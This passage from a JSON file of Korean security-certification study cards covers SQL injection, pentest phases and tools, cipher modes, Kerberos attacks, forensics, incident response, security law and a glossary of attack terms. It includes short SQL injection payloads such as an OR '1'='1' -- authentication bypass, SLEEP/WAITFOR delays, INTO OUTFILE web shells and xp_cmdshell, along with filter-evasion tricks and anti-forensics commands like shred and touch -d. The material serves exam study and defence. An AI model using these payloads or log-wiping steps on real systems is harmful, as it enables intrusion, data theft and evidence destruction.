        "<strong>Time-based Blind:</strong> MySQL <code>SLEEP(5)</code>, PostgreSQL <code>pg_sleep()</code>, MSSQL <code>WAITFOR DELAY '0:0:5'</code>, Oracle <code>dbms_lock.sleep()</code>. 응답 지연 여부로 판별하며 로그에 흔적이 적다.",
        "<strong>2차(Stored) Injection:</strong> 게시글·프로필 등에 저장된 값이 이후 다른 기능(관리자 화면·통계 배치)에서 검증 없이 질의에 결합되어 실행. 입력 시점이 아니라 <strong>사용 시점</strong>에 터지므로 저장 단계 필터만으로는 막을 수 없다.",
        "<strong>우회 기법:</strong> 공백 대신 <code>/**/</code>·<code>%09</code>·괄호, 대소문자 혼용(<code>UnIoN</code>), 인코딩(URL·유니코드·16진수), 주석으로 뒷부분 절단(<code>--</code>, <code>#</code>), <code>OR '1'='1' --</code>로 인증 우회.",
        "<strong>피해 범위:</strong> 인증 우회, 개인정보 대량 유출, 파일 읽기·쓰기(<code>INTO OUTFILE</code>로 웹셸), MSSQL <code>xp_cmdshell</code>로 OS 명령 실행, 계정 권한 상승.",
        "<strong>방어 5계층:</strong> ① <strong>PreparedStatement(바인딩 변수)</strong>로 코드와 데이터 분리 ② 최소 권한 DB 계정(애플리케이션 계정에 DROP·FILE 권한 금지) ③ 저장 프로시저·ORM 화이트리스트 ④ 오류 메시지 일반화 및 DB 버전 은닉 ⑤ WAF·입력 검증(길이·타입·허용 문자). 근본 대책은 언제나 ①이다."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "취약점 진단 도구·모의해킹 5단계·CVSS 위험도 산정",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>모의해킹 5단계:</strong> ① 정보수집(Footprinting/OSINT — WHOIS, DNS, 구글 해킹, <code>theHarvester</code>) ② 스캐닝(<code>nmap</code>, <code>masscan</code>) ③ 취약점 분석(<code>Nessus</code>, <code>OpenVAS</code>, <code>Nikto</code>) ④ 익스플로잇(<code>Metasploit</code>, <code>sqlmap</code>, <code>Burp</code>) ⑤ 보고서 작성·검증.",
        "<strong>Nmap 주요 옵션:</strong> <code>-sS</code>(SYN 스텔스, root 필요), <code>-sT</code>(TCP connect), <code>-sU</code>(UDP), <code>-sV</code>(버전 탐지), <code>-O</code>(OS 추정), <code>-p-</code>(전체 65535), <code>-Pn</code>(ICMP 무시), <code>-T4</code>(속도), <code>--script vuln</code>(NSE 취약점 스크립트), <code>-oX</code>(XML 출력).",
        "<strong>스캔 응답 판별:</strong> SYN+ACK=열림, RST=닫힘, 무응답=필터링(방화벽 DROP). <code>-sF</code>/<code>-sN</code>/<code>-sX</code>는 닫힌 포트가 RST를 보내지 않는 RFC 793 동작을 이용한 스텔스 스캔이며, 윈도우 대상으로는 신뢰할 수 없다.",
        "<strong>웹 진단 도구:</strong> Burp Suite·OWASP ZAP(프록시·리피터·스캐너), <code>sqlmap</code>(자동 SQLi), <code>Nikto</code>(서버 설정·구버전 점검), <code>dirb</code>/<code>gobuster</code>(디렉터리 탐색), <code>wfuzz</code>(파라미터 퍼징), <code>Searchsploit</code>(익스플로잇 DB 검색).",
        "<strong>CVSS v3.1:</strong> 기본 점수 0.0~10.0, 8개 지표 — AV(공격 경로), AC(공격 복잡도), PR(필요 권한), UI(사용자 상호작용), S(범위 변경), C/I/A(기밀성·무결성·가용성 영향). 0.1~3.9 Low, 4.0~6.9 Medium, 7.0~8.9 High, 9.0~10.0 Critical. 시간·환경 지표로 조정.",
        "<strong>식별자 체계:</strong> CVE(공개 취약점 고유 번호), CWE(취약점 유형 분류, 예: CWE-89 SQLi, CWE-79 XSS), CVSS(심각도 점수), KISA 취약점 점검 기준(리눅스 U-01~U-73, 윈도우 W-01~W-xx).",
        "<strong>법적 전제:</strong> 정보통신망법 제48조(침해금지)에 따라 <strong>사전 서면 동의(진단 범위·기간·시간대)</strong> 없이 스캔·익스플로잇을 수행하면 불법이다. 운영 중 서비스는 부하·가용성 영향을 고려해 시간대를 합의한다.",
        "<strong>보고서 구성:</strong> 개요·범위·방법론 → 요약(위험도 분포) → 취약점별 상세(항목·위험도·재현 절차·증적 캡처·영향) → 조치 권고(단기·중기·장기) → 재진단 결과. 위험도는 CVSS와 자산 중요도를 함께 반영한다."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "암호학·정보보안 일반",
      "title": "블록암호 인증 운영모드(ECB·CBC·CTR·GCM·CCM)와 패딩 오라클",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>ECB:</strong> 블록마다 독립 암호화. 동일 평문 블록이 동일 암호문이 되어 패턴이 노출(펭귄 이미지 사례). 병렬 처리 가능, IV 불필요하지만 <strong>실무 사용 금지</strong>.",
        "<strong>CBC:</strong> 직전 암호문과 XOR 후 암호화. 암호화는 순차, 복호화는 병렬 가능. <strong>IV 재사용 금지</strong>, PKCS#7 패딩 필요. 비트 플리핑으로 앞 블록 평문을 변조할 수 있고, 패딩 검증 오류 메시지가 다르면 <strong>패딩 오라클 공격</strong>(POODLE·BEAST 계열)에 노출된다.",
        "<strong>CFB/OFB:</strong> 블록 암호를 스트림 암호처럼 운용. CFB는 이전 암호문을 피드백(복호화 병렬 불가), OFB는 이전 출력을 피드백(오류 전파 없음, 동기화 필요).",
        "<strong>CTR:</strong> <code>Nonce||Counter</code>를 암호화한 키스트림과 평문을 XOR. 완전 병렬·랜덤 액세스 가능, 패딩 불필요. <strong>같은 키에서 nonce가 재사용되면 키스트림이 재사용</strong>되어 두 평문의 XOR이 노출된다.",
        "<strong>GCM:</strong> CTR 암호화 + GHASH 인증 태그를 결합한 <strong>AEAD</strong> 모드. 기밀성과 무결성을 동시 제공하며 96bit IV, 128bit 태그가 권장. IV(카운터) 재사용 시 인증키(H)가 복원되어 위조가 가능하므로 <strong>nonce 관리가 생명</strong>이다.",
        "<strong>CCM:</strong> CTR + CBC-MAC 조합의 AEAD. 무선 802.11i(CCMP)에서 사용. GCM보다 구현이 단순하지만 병렬성은 낮다.",
        "<strong>모드 선택 기준:</strong> 저장 데이터(디스크)는 XTS/CBC, 네트워크 전송은 GCM(AEAD), 하드웨어 제약 환경은 CCM. 인증 없는 CBC·CTR 단독 사용은 무결성 결여로 위험.",
        "<strong>관련 공격:</strong> 패딩 오라클(CBC, 오류 응답 차이), 비트 플리핑(CBC·CTR), IV 재사용(CTR·GCM), sweet32(64bit 블록 암호 대량 트래픽 충돌)."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "암호학·정보보안 일반",
      "title": "Kerberos 인증 흐름·전자봉투·이중서명(SET) 구조 비교",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>Kerberos 개요:</strong> 대칭키 기반 티켓 인증 프로토콜, <strong>KDC(AS + TGS)</strong>, 포트 <strong>88/TCP·UDP</strong>. 사용자 비밀번호 해시를 마스터키로 사용하며 평문 비밀번호는 네트워크에 전송하지 않는다.",
        "<strong>3단계 흐름:</strong> ① <code>AS-REQ/AS-REP</code> — 인증 후 <strong>TGT</strong>와 세션키 발급 ② <code>TGS-REQ/TGS-REP</code> — TGT로 접근할 서비스의 <strong>Service Ticket</strong> 발급 ③ <code>AP-REQ/AP-REP</code> — 서버에 티켓 제시, 상호 인증. 이후 티켓 갱신(<code>TGS-REQ</code>)으로 재인증 없이 사용.",
        "<strong>취약점·공격:</strong> AS-REP Roasting(사전 인증 비활성 계정), <strong>Kerberoasting</strong>(SPN 계정 티켓을 오프라인 크래킹), Golden Ticket(krbtgt 해시로 무제한 위조), Silver Ticket(서비스 계정 해시), 시간 오차 5분 초과 시 인증 실패, KDC 단일 장애점.",
        "<strong>대응:</strong> 사전 인증 강제, 서비스 계정 긴 랜덤 암호(25자 이상)·gMSA, krbtgt 주기 변경, AES 전용( RC4 비활성), 관리자 계정 티켓 수명 단축, NTP 시간 동기화, 이벤트 4768·4769 모니터링.",
        "<strong>전자봉투:</strong> 대용량 문서는 속도가 빠른 <strong>대칭키(세션키)</strong>로 암호화하고, 그 세션키만 수신자의 <strong>공개키</strong>로 암호화해 함께 보낸다. 하이브리드 방식으로 기밀성과 성능을 동시에 확보하며, 세션키는 매 건 새로 생성한다.",
        "<strong>이중서명(SET):</strong> 구매자는 OI(주문정보) 해시와 PI(지불정보) 해시를 결합해 한 번만 서명한다. 상점은 PI를 볼 수 없고 카드사는 OI를 볼 수 없어 <strong>프라이버시와 부인방지</strong>를 동시에 만족한다. 현재는 토큰화(PAN 대체)·3-D Secure가 실무 표준.",
        "<strong>전자서명과의 구분:</strong> 전자서명은 무결성·인증·부인방지 3가지를 보장하지만 <strong>기밀성은 제공하지 않는다</strong>. 기밀성이 필요하면 서명 후 암호화(또는 전자봉투)를 별도로 적용해야 한다."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "보안 관리·법규",
      "title": "디지털 포렌식 증거 수집 절차·휘발성 순서·연계보관성",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>5대 원칙:</strong> ① 정당성(적법 절차·영장·동의) ② 재현성(동일 절차로 동일 결과) ③ 신속성(휘발성 데이터 선점) ④ <strong>연계보관성(Chain of Custody — 수집·이송·보관·분석·제출 각 단계의 취급자·일시·장소 기록)</strong> ⑤ 무결성(해시값으로 원본과 사본 동일성 증명).",
        "<strong>휘발성 순서(RFC 3227):</strong> CPU 레지스터·캐시 → 라우팅 테이블·ARP 캐시·프로세스 목록 → <strong>RAM(메모리 덤프)</strong> → 임시 파일·스왑 → 디스크(비휘발성) → 원격 모니터링·로그 → 백업·아카이브. 위에서 아래로 갈수록 휘발성이 낮다.",
        "<strong>절차:</strong> 사전 준비(영장·도구·인력) → 현장 보존(사진·출입통제) → 휘발성 증거 수집 → 디스크 이미징(<code>dd</code>·<code>dcfldd</code>·FTK Imager, <strong>Write Blocker</strong> 사용) → 증거 포장·이송 → 분석 → 보고서 → 법정 제출.",
        "<strong>도구:</strong> EnCase·FTK(상용 종합), Autopsy·TSK(오픈소스), Volatility(메모리 분석), <code>dd</code>/<code>dcfldd</code>(이미징), <code>sha256sum</code>(무결성), Wireshark·tcpdump(네트워크 증거), <code>sleuthkit</code>(파일시스템).",
        "<strong>무결성 검증:</strong> 수집 즉시 원본과 사본의 SHA-256 해시를 계산해 대조하고, 원본은 봉인 보관, 분석은 <strong>사본</strong>으로 수행. 해시가 다르면 증거 능력이 상실된다.",
        "<strong>안티포렌식:</strong> 타임스탬프 조작(<code>touch -d</code>), 로그 삭제·와이핑(<code>shred</code>·<code>cipher /w</code>), 파일 슬랙·MFT 조작, 스테가노그래피, 암호화(랜섬웨어·볼륨 암호화), USB 흔적 삭제. 대응은 아티팩트 교차 검증(레지스트리·프리페치·이벤트로그·$MFT·저널).",
        "<strong>윈도우 아티팩트:</strong> <code>NTUSER.DAT</code>·<code>UsrClass.dat</code>(사용자 행위), <code>Amcache</code>·<code>Prefetch</code>(실행 흔적), <code>$MFT</code>·<code>$UsnJrnl</code>(파일 생성·변경), 이벤트 로그(4624·4625·4688·7045), 브라우저 히스토리, <code>pagefile.sys</code>·<code>hiberfil.sys</code>.",
        "<strong>법적 효력:</strong> 위법 수집 증거는 배제될 수 있고, 디지털 증거는 전문법칙의 예외(제313조) 요건을 충족해야 증거 능력이 인정된다. 그래서 연계보관성 기록이 곧 증거 능력이다."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "보안 관리·법규",
      "title": "침해사고 대응 절차 7단계와 신고·공유 체계",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>7단계(국내 실무 기준):</strong> ① 사전 준비(대응 조직·연락망·도구·모의훈련) ② 징후 포착(IDS·SIEM 경보, 사용자 신고) ③ 정밀 분석(로그·패킷·악성코드 분석으로 공격 경로 규명) ④ 전파 및 보고(내부 보고 체계, 외부 신고) ⑤ 대응·억제(격리·차단·계정 잠금) ⑥ 복구(백업 복원·서비스 정상화) ⑦ 보안강화 및 사후 분석(원인 분석·재발방지).",
        "<strong>NIST 800-61과 대응:</strong> 준비 → 탐지·분석 → 억제·근절·복구 → 사후 활동. 국내 7단계와 순서만 다를 뿐 <strong>증거 보존 → 격리 → 근절 → 복구 → 학습</strong>의 흐름은 동일하다.",
        "<strong>억제 전략:</strong> 감염 단말 네트워크 차단(스위치 포트 shutdown·VLAN 격리), 방화벽·IPS 룰로 C&C IP·도메인 차단, 침해 계정 비활성·비밀번호 일괄 변경, 필요 시 서비스 일시 중단. 억제보다 <strong>증거 보존이 우선</strong>되는 경우(포렌식 대상)를 먼저 판단한다.",
        "<strong>신고 시한:</strong> 개인정보 유출은 인지 후 <strong>72시간 이내</strong> 정보주체 통지(1천 명 이상 유출 시 개인정보보호위원회·KISA 신고), 정보통신서비스 침해사고는 <strong>24시간 이내</strong> KISA(118) 신고(망법 제48조의3), 전자금융사고는 금융회사가 금융감독원에 지체 없이 보고.",
        "<strong>공유 체계:</strong> KISA KrCERT/CC(침해사고 접수·기술 지원), ISAC(업종별 정보공유분석센터 — 금융·통신·에너지), CERT(기업 내부 대응팀), 경찰청 사이버수사국(형사 사건), 과기정통부(정책).",
        "<strong>대응 조직 역할:</strong> CISO(의사결정·대외 보고), 보안관제팀(24×7 모니터링), 사고대응팀(분석·복구), 법무·홍보(법적 검토·공지), 서비스 운영팀(복구 협조). 사전에 <strong>의사결정 권한과 연락망</strong>을 문서화해야 한다.",
        "<strong>사후 활동:</strong> 타임라인 재구성, 근본원인분석(RCA), IOC 추출·공유, 취약점 패치·정책 개선, 재발방지 대책 이행 점검, 모의훈련(레드팀·테이블톱)으로 검증.",
        "<strong>실무 함정:</strong> 증거 확보 없이 재부팅·재설치를 먼저 하면 원인 규명이 불가능해지고, 신고 시한을 넘기면 과태료·과징금 대상이 된다. 통지는 <strong>유출 인지 시점</strong>부터 기산한다."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "보안 관리·법규",
      "title": "정보통신망법 vs 전자서명법 vs 전자금융거래법 핵심 비교",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>정보통신망법:</strong> 정보통신서비스 제공자의 안전성 확보조치(제45조), 침해사고 신고·통지(제48조의3), 이용자 정보 보호, 스팸规制. 2020년 데이터 3법 개정으로 개인정보 관련 조항 상당수가 <strong>개인정보보호법으로 이관</strong>되어 일반법은 개인정보보호법, 망법은 통신서비스 특례를 담당한다.",
        "<strong>전자서명법:</strong> 2020년 12월 전부개정으로 <strong>공인전자서명·공인인증기관 제도 폐지</strong>. 전자서명은 법령이 정한 경우 또는 당사자 약정에 따라 효력이 인정되며, 인증기관은 자유롭게 사업 가능(평가·인정은 민간). 전자문서의 서면 효력은 전자문서법이 담당.",
        "<strong>전자금융거래법:</strong> 전자금융거래의 안전성·신뢰성 확보. <strong>접근매체(비밀번호·OTP·인증서·생체정보)</strong>의 양도·대여·대출 금지, 전자금융사고 신고·이용자 통지 의무, 사고 책임 원칙 — 이용자의 고의·중과실이 없으면 금융회사·전자금융업자가 손실을 부담.",
        "<strong>비교 축:</strong> ① 목적(망 이용 촉진·정보보호 / 전자서명 효력·인증 신뢰 / 금융거래 안전) ② 적용대상(정보통신서비스 제공자 / 서명·인증 사업자·이용자 / 금융회사·전자금융업자·이용자) ③ 핵심 의무(안전조치·신고 / 효력 요건·인증 / 접근매체 관리·사고 책임).",
        "<strong>벌칙 비교:</strong> 망법상 침해사고 신고 태만은 과태료, 개인정보 유출·목적 외 이용은 개인정보보호법에 따라 <strong>5년 이하 징역 또는 5천만원 이하 벌금</strong> 및 전체 매출액의 3% 이하 과징금(2026. 9. 11. 시행 개정으로 재범·1천만 명 이상 피해·시정명령 불이행 시 10%·50억원 가중 상한 신설). 전금법상 접근매체 양도·대여는 <strong>3년 이하 징역 또는 2천만원 이하 벌금</strong>.",
        "<strong>겸직·조직 규정:</strong> 망법상 일정 규모 이상 정보통신서비스 제공자는 정보보호 최고책임자(CISO)를 지정해야 하고, 자산 5조원 이상(또는 5천억원 이상 + ISMS 의무) 기업의 CISO는 CIO 등 타 업무 총괄 임원 겸직이 제한된다.",
        "<strong>시험 포인트:</strong> 신고 시한(개인정보 72시간 / 침해사고 24시간), 접근매체 정의, 공인인증 폐지 시점(2020.12.10), 데이터 3법 이관(2020.8.5)을 연도와 함께 묶어 외운다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] ASLR (Address Space Layout Randomization)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 프로그램 실행 시마다 스택, 힙, 라이브러리 메모리 주소를 난수화하여 고정된 주소를 노리는 셸코드 실행을 차단하는 메모리 보호 기법.",
        "<strong>출제 포인트:</strong> 메모리 보호 기법 5종(ASLR·DEP·Canary·SafeSEH·ASCII Armor)을 묶어 묻고, ASLR은 '주소 난수화', DEP는 '실행 권한 박탈'로 역할을 구분시키는 문제가 단골이다.",
        "<strong>함정·암기:</strong> ASLR만으로는 우회 가능(Bruteforce·정보 유출 결합)하므로 DEP·Canary와 다계층으로 적용해야 한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] DEP / NX (Data Execution Prevention / No-Execute)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 스택 및 힙 메모리 영역의 실행 권한을 원천 박탈하여 버퍼에 삽입된 악성 바이트 코드가 구동되지 못하도록 차단하는 기술.",
        "<strong>출제 포인트:</strong> DEP는 NX 비트로 스택·힙의 실행 권한을 제거해 셸코드 실행을 막고, 우회 기법으로 ROP(Return Oriented Programming)가 출제된다.",
        "<strong>함정·암기:</strong> DEP는 '데이터 실행 차단', ASLR은 '주소 은닉'이다. 두 기법의 대상이 다르다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] Stack Canary (스택 카나리 (스택 가드))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 함수의 지역변수와 SFP(복귀주소) 사이에 무작위 난수 카나리 값을 삽입하여, 함수 종료 시 카나리 변조 여부를 검사해 오버플로우를 감지하는 기법.",
        "<strong>출제 포인트:</strong> 함수 진입 시 카나리를 삽입하고 종료 시 검증해 __stack_chk_fail로 프로세스를 종료하는 원리, 카나리 값 유출·우회(SRP)가 출제된다.",
        "<strong>함정·암기:</strong> 카나리는 '반환 주소 변조 탐지'일 뿐 복구 기능은 없다. 프로세스는 종료된다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] TOCTOU (Time of Check to Time of Use)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 권한 검사 시점과 실제 자원 사용 시점 사이의 극미한 시간차를 악용하여 심볼릭 링크를 교체해 관리자 권한을 탈취하는 경쟁 조건 취약점.",
        "<strong>출제 포인트:</strong> 경쟁 조건의 대표 유형으로, 권한 검사 시점과 사용 시점 사이의 시간차를 노리는 공격. 대응은 원자적 연산·파일 디스크립터 기반 처리다.",
        "<strong>함정·암기:</strong> 심볼릭 링크 교체로 root 파일을 덮어쓰는 시나리오가 대표 사례다. '검사'와 '사용' 사이가 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] Rootkit (루트킷)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 시스템 관리자 권한을 획득한 후 침투 사실을 숨기기 위해 ps, ls, netstat 등 명령어를 변조하거나 커널 LKM을 조작하여 프로세스 및 파일을 은닉하는 도구 세트.",
        "<strong>출제 포인트:</strong> 사용자 영역·커널 영역 루트킷의 차이, 탐지(rkhunter·chkrootkit), 커널 감염 시 신뢰 부팅 매체 사용이 출제된다.",
        "<strong>함정·암기:</strong> ps·ls 결과를 신뢰할 수 없게 만드는 것이 목적이다. 라이브 시스템 검사만으로는 불충분하다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] wtmp / utmp (리눅스 로그인 계정 로그)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> wtmp는 성공한 로그인/로그아웃/재부팅 전체 누적 이력(last 조회), utmp는 현재 접속 중인 활성 사용자 상태(who/w 조회)를 기록하는 바이너리 로그.",
        "<strong>출제 포인트:</strong> last(wtmp), who/w/users(utmp) 명령 매칭 문제로 출제된다. wtmp는 이력, utmp는 현재 접속 상태다.",
        "<strong>함정·암기:</strong> wtmp는 '과거 로그인 기록', utmp는 '지금 접속 중'이다. 두 파일을 바꿔 외우면 오답이 된다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] btmp / lastlog (접속 실패 및 최종 접속 로그)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> btmp는 로그인 실패 시도 이력(lastb 조회), lastlog는 각 사용자 계정별 최종 접속 일시 및 출발지 IP(lastlog 조회)를 기록하는 바이너리 로그.",
        "<strong>출제 포인트:</strong> lastb(btmp, 실패 이력)와 lastlog(계정별 최종 접속)의 구분, 무차별 대입 탐지에 활용되는 점이 출제된다.",
        "<strong>함정·암기:</strong> btmp는 '실패', lastlog는 '계정별 마지막 성공'이다. 파일 권한(600)과 무결성도 확인 대상이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] Sticky Bit (스티키 비트 (1000))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> /tmp 공용 디렉토리에 부여되어 누구나 파일을 생성할 수 있으나, 삭제 및 수정은 오직 해당 파일의 소유자와 root만 가능하도록 제한하는 특수 권한 비트.",
        "<strong>출제 포인트:</strong> /tmp처럼 공용 디렉터리에 설정해 파일 소유자·root만 삭제 가능하게 하는 권한(1000, drwxrwxrwt)으로 출제된다.",
        "<strong>함정·암기:</strong> SetUID(4000)·SetGID(2000)·Sticky(1000)의 숫자와 효과를 3종 세트로 외운다. t는 실행 권한 있음, T는 없음이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] PAM (Pluggable Authentication Modules)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 응용프로그램 재컴파일 없이 시스템 인증 정책을 교체할 수 있는 플러그인 모듈 인터페이스 (required, requisite, sufficient, optional 플래그 운영).",
        "<strong>출제 포인트:</strong> auth·account·password·session 4개 모듈 타입과 required·requisite·sufficient·optional 4개 제어 플래그의 동작 차이가 출제된다.",
        "<strong>함정·암기:</strong> required는 실패해도 나머지를 수행(원인 은닉), requisite는 즉시 중단이다. 이 차이가 핵심 함정이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] chattr (+i) (파일 불변 속성 설정)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 리눅스 파일에 +i(Immutable) 속성을 부여할 경우 root 권한자라 할지라도 파일의 수정, 삭제, 이름 변경, 링크 생성을 원천 차단하는 명령어.",
        "<strong>출제 포인트:</strong> 불변(+i)·추가만 허용(+a) 속성과 lsattr 확인, root도 삭제 불가라는 점이 출제된다.",
        "<strong>함정·암기:</strong> 파일 권한(chmod)과 속성(chattr)은 다르다. +i는 삭제·수정·이름변경 모두 차단한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] SYN Cookie (신 쿠키)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SYN Flooding 공격 시 서버 메모리 백로그 큐를 소진하지 않고, 클라이언트 연결 정보를 암호화 해시하여 TCP Sequence Number에 인코딩해 회신하는 방어 기법.",
        "<strong>출제 포인트:</strong> SYN 플러드 대응으로 백로그가 차기 전에 쿠키(시퀀스 번호에 MAC 결합)를 생성해 핸드셰이크를 완성하는 원리가 출제된다.",
        "<strong>함정·암기:</strong> 쿠키는 '상태를 저장하지 않는' 기법이다. 커넥션 테이블 고갈 자체를 막는 것이 목적이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] Land Attack (랜드 어택)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 패킷의 출발지 IP/Port와 목적지 IP/Port를 희생자 자신의 IP/Port로 조작하여 자기 자신과 무한 루프 연결을 유발시키는 서비스 거부 공격.",
        "<strong>출제 포인트:</strong> 출발지 IP·포트를 목적지와 동일하게 위조해 수신 측이 자기 자신에게 응답하게 만드는 고전 DoS로, 라우터의 ingress 필터링으로 차단한다.",
        "<strong>함정·암기:</strong> 현대 장비는 대부분 패치되어 통하지 않는다. '고전 공격'이라는 위치를 기억한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] Smurf Attack (스머프 어택)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 출발지 IP를 희생자 IP로 위조한 후 다이렉트 브로드캐스트 주소로 ICMP Echo Request를 전송하여 네트워크 내 모든 호스트의 응답을 희생자에게 증폭 집중시키는 공격.",
        "<strong>출제 포인트:</strong> 출발지 IP를 피해자로 스푸핑한 ICMP Echo를 브로드캐스트로 보내 다수 호스트의 응답을 피해자에게 집중시키는 증폭 공격이다.",
        "<strong>함정·암기:</strong> 증폭률은 브로드캐스트 응답 수에 비례한다. 대응은 directed broadcast 차단과 IP 스푸핑 필터링이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] TearDrop (티어드롭 어택)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> IP 패킷 단편화 시 오프셋 값을 인위적으로 중첩·왜곡시켜 수신 호스트가 패킷을 재조합하는 과정에서 크래시 및 재부팅을 유발하는 취약점 공격.",
        "<strong>출제 포인트:</strong> IP 단편화 오프셋을 조작해 재조립 시 오버랩·길이 오류를 유발하는 공격으로, OS 패치와 단편화 검사로 대응한다.",
        "<strong>함정·암기:</strong> '단편화 조작' 계열(Teardrop·Ping of Death·Jolt2)을 함께 묶어 외운다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] Slowloris (슬로로리스)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> HTTP 요청 헤더의 끝을 알리는 개행문자(\\r\\n\\r\\n)를 전송하지 않고 불완전한 헤더를 천천히 유지하여 웹 서버의 가용 연결 슬롯을 고갈시키는 L7 DoS 공격.",
        "<strong>출제 포인트:</strong> HTTP 헤더를 아주 느리게 나눠 전송해 커넥션을 오래 점유하는 L7 DoS. 대응은 커넥션 타임아웃·최대 헤더 수·리버스 프록시 버퍼링이다.",
        "<strong>함정·암기:</strong> 패킷량이 적어 트래픽 기반 탐지를 우회한다. '동시 연결 수'와 '응답 완료 시간' 지표가 탐지 포인트다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] RUDY (R-U-Dead-Yet (Slow HTTP POST))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> HTTP POST 요청 시 Content-Length를 거대하게 설정하고 본문 바이트 데이터를 극도로 느린 속도로 분할 전송하여 서버 연결을 장시간 점유하는 공격.",
        "<strong>출제 포인트:</strong> Content-Length를 크게 선언하고 본문을 1바이트씩 천천히 보내 커넥션을 점유하는 Slow HTTP POST 공격이다.",
        "<strong>함정·암기:</strong> Slowloris(헤더)·RUDY(본문)·Slow Read(응답) 3종을 나눠 외운다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] IPSec (AH / ESP) (IP Security Protocol)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 네트워크 계층(L3) VPN 표준 프로토콜로, AH는 인증과 무결성만 제공(NAT 불가), ESP는 기밀성(암호화), 무결성, 인증을 모두 제공(NAT-T 지원).",
        "<strong>출제 포인트:</strong> AH(무결성·인증, 암호화 없음, 프로토콜 51)와 ESP(암호화+무결성, 프로토콜 50), 전송 모드·터널 모드 조합이 출제된다.",
        "<strong>함정·암기:</strong> AH는 NAT 통과가 불가능해 실무에서는 ESP를 쓴다. 'AH=인증만, ESP=암호화+인증'이 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] IKE (Internet Key Exchange (UDP 500))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> IPSec에서 양단 호스트 간 보안 결합(SA) 협상 및 대칭 세션키를 Diffie-Hellman 알고리즘으로 안전하게 자동 생성·교환하는 표준 프로토콜.",
        "<strong>출제 포인트:</strong> UDP 500(및 NAT-T 4500) 기반으로 SA를 협상하는 프로토콜, Phase 1(ISAKMP SA)·Phase 2(IPSec SA) 2단계 구조가 출제된다.",
        "<strong>함정·암기:</strong> IKE는 '키 교환·협상'이고 실제 데이터 보호는 ESP/AH가 담당한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] WPA3 SAE (동등동시인증 (SAE Handshake))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> WPA3 무선 LAN 표준에 도입된 상호 인증 프로토콜로, 강력한 암호화 키 교환을 통해 기존 4-Way Handshake의 오프라인 사전 대입 공격을 원천 무력화함.",
        "<strong>출제 포인트:</strong> SAE(Dragonfly)로 오프라인 사전공격을 무력화하고 PFS를 제공하며, OWE·192bit Suite-B·802.11w 관리프레임 보호가 함께 출제된다.",
